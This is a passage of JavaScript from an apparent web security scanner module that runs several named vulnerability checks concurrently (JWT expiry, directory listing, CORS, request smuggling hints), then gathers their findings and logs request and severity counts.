    ['JWT expiry ignored',      testJwtExpiry],
    ['Directory listing',       testDirectoryListing],
    ['CORS advanced',           testCorsAdvanced],
    ['Request smuggling hints', testRequestSmugglingHints],
  ];

  const results = await Promise.allSettled(
    tests.map(([, fn]) => fn(baseUrl, signal)),
  );

  for (const [i, settled] of results.entries()) {
    const [name] = tests[i];
    if (settled.status === 'fulfilled') {
      findings.push(...settled.value.findings.map((f) => ({ ...f, module: 'attacks-advanced' })));
      totalRequests += settled.value.tested.length;
    } else {
      log(`${name}: ${settled.reason?.message ?? 'failed'}`, 'warning');
    }
  }

  const critical = findings.filter((f) => f.severity === 'critical').length;
  const high = findings.filter((f) => f.severity === 'high').length;
  log(`Advanced tests complete — ${totalRequests} requests, ${findings.length} finding(s) [crit:${critical} high:${high}]`);

  return {
    findings,
    data: { requestsSent: totalRequests, findingsBySeverity: { critical, high, medium: findings.filter((f) => f.severity === 'medium').length } },
  };
}
